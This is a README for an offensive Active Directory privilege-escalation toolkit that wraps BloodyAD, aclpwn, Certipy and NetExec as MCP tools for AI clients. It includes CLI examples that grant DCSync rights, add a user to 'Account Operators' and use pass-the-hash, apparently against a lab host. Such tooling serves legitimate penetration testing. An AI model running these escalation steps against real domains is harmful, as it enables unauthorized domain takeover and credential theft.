# adpwn-tools

BloodyAD + aclpwn AD privilege-escalation MCP toolkit.

---

## Acknowledgements

This toolkit builds on the excellent work of:

- **BloodyAD** — CravateRouge (Baptiste Crepin) — https://github.com/CravateRouge/bloodyAD
- **aclpwn.py / Invoke-ACLPwn** — Fox-IT — https://github.com/fox-it/aclpwn.py
- **Certipy** — Oliver Lyak (ly4k) — https://github.com/ly4k/Certipy
- **NetExec** (nxc) — Pennyw0rth community (successor to CrackMapExec) — https://github.com/Pennyw0rth/NetExec

The vendored LDAP primitives and MCP wrappers are original to this project; the underlying techniques and reference implementations belong to the authors above.

---

## Directory layout (self-contained)

```
adpwn-tools/          ← clone / push this whole folder
├── adpwn/            ← vendored LDAP-primitive library
│   ├── __init__.py
│   ├── config.py     ← Identity, connect_ldap, AuthError
│   ├── primitives.py ← raw LDAP ACL operations
│   ├── exploitation.py ← ExploitState / restore-journal writer
│   └── restore.py    ← RestoreOperation / RestoreException
├── tools/
│   ├── __init__.py
│   └── _async_runner.py  ← run_sync, launch, fetch helpers
├── adpwn_cli.py      ← standalone CLI (no MCP required)
├── adpwn_tools.py    ← async MCP tool functions
├── autobloody_tool.py ← subprocess wrapper for autobloody
├── bloodyad_tool.py  ← subprocess wrapper for bloodyAD
├── certipy_tool.py   ← subprocess wrapper for Certipy (AD CS)
├── netexec_tool.py   ← subprocess wrapper for NetExec (nxc)
├── server.py         ← FastMCP server entry point
├── test_client.py    ← minimal MCP client sketch
├── examples/
│   └── bloodhound_to_autobloody.py  ← end-to-end collection + pathfinding example
├── setup.py
├── requirements.txt
└── README.md
```

Everything is self-contained inside this repo — no sibling directories needed.

---

## Installation

### Recommended: virtual environment (required on Kali / PEP 668 systems)

Modern Debian-based systems (including Kali) mark the system Python as externally managed. Do **not** use `--break-system-packages`.

```bash
# From the cloned adpwn-tools directory
python3 -m venv .venv
source .venv/bin/activate

pip install -U pip
pip install -e .          # installs the package + ldap3 + fastmcp + bloodyAD
# optional additional tools
pip install autobloody
pip install certipy-ad    # or: apt install certipy-ad
pipx install netexec      # or: apt install netexec
```

After activation, use `python server.py` / `python test_client.py` as normal.

### Alternative: pipx (CLI only)

```bash
pipx install -e .
```

### Notes
- `bloodyAD` currently pulls `cryptography==44.0.2`. If you also have packages that require `cryptography>=45` (e.g. `joserfc`), you may see a resolver warning. The toolkit itself works; pin or upgrade carefully inside the venv if you need both.
- Pass-the-hash over pure LDAP (ldap3) has limitations; prefer the bloodyAD / autobloody subprocess wrappers for full PtH coverage.

---

## MCP server

```bash
# inside the activated venv
python server.py
```

Then point your MCP client (Claude Desktop, Cursor, etc.) at:

```json
{
  "mcpServers": {
    "adpwn-tools": {
      "command": "/absolute/path/to/.venv/bin/python",
      "args": ["/absolute/path/to/server.py"]
    }
  }
}
```

Exposed tool families:
- **adpwn_*** — vendored LDAP primitives (GenericAll, DCSync, RBCD, group membership, owner, password reset, restore)
- **bloodyad_*** — bloodyAD subprocess wrappers
- **autobloody_*** — pathfinding against BloodHound Neo4j
- **certipy_*** — AD CS enumeration and abuse (find / req / auth)
- **nxc_*** — NetExec scalable LDAP/SMB enumeration, roasting, and BloodHound collection (`nxc_bloodhound`)

---

## End-to-end example: BloodHound collection → autobloody

See `examples/bloodhound_to_autobloody.py`.

Typical flow:

```bash
# 1. Collect data (JSON files land in cwd)
python examples/bloodhound_to_autobloody.py   # or call the functions yourself

# 2. Import bloodhound_data.zip into BloodHound / Neo4j
#    (GUI Upload Data, or bloodhound-python)

# 3. Once Neo4j is populated, autobloody can find and optionally apply paths
```

The example script pauses so you can import the zip before calling autobloody. Adjust `dbsource` / `dbtarget` to the exact BloodHound name labels (usually `USER@DOMAIN` and `DOMAIN`, case-sensitive).

---

## CLI quick-start

```bash
# Grant DCSync to a low-priv user
python adpwn_cli.py dcsync \
    --host 10.10.11.100 --domain corp.local \
    --user svc-alfresco --password s3rvice \
    --trustee svc-alfresco

# Add member to a group
python adpwn_cli.py add-member \
    --host 10.10.11.100 --domain corp.local \
    --user svc-alfresco --password s3rvice \
    --group "Account Operators" --member svc-alfresco

# Undo all changes from a restore journal
python adpwn_cli.py restore \
    --host 10.10.11.100 --domain corp.local \
    --user svc-alfresco --password s3rvice \
    --file /tmp/adpwn-20261025-090000-abc12.restore
```

Pass-the-hash: use `--nthash <NTHASH>` (bare or `LM:NT`) instead of `--password`.
Note: PtH over pure LDAP (ldap3) has limitations; for full PtH coverage use
`bloodyad_tool.py` or `autobloody_tool.py` which invoke bloodyAD/autobloody
via subprocess.

---

## Restore journals

Every write operation produces a `.restore` JSON file in `/tmp/`.
The file records the before-state of each LDAP write (original SD bytes, original
group membership, etc.).  Running `adpwn_cli.py restore --file <path>` replays
every recorded change in reverse to return the environment to its original state.

`reset_password` operations are marked non-reversible (original password is
never stored); the restore step will warn and skip.

---

## Changes from original repo

| File | Change |
|------|--------|
| `adpwn/` | **Added** – entire package was missing |
| `tools/_async_runner.py` | **Added** – was missing |
| `adpwn_tools.py` | Fixed `_HERE`/`_PARENT` sys.path; renamed `target_group` → `target` |
| `adpwn_cli.py` | No functional changes (parameter was already `target`) |
| `autobloody_tool.py` | Unchanged |
| `bloodyad_tool.py` | Unchanged |
| `server.py` | **Added** – FastMCP server |
| `test_client.py` | **Added** – MCP client sketch |
| `certipy_tool.py` | **Added** – Certipy wrapper |
| `netexec_tool.py` | **Added** – NetExec wrapper (incl. BloodHound collection) |
| `examples/bloodhound_to_autobloody.py` | **Added** – end-to-end collection + pathfinding example |
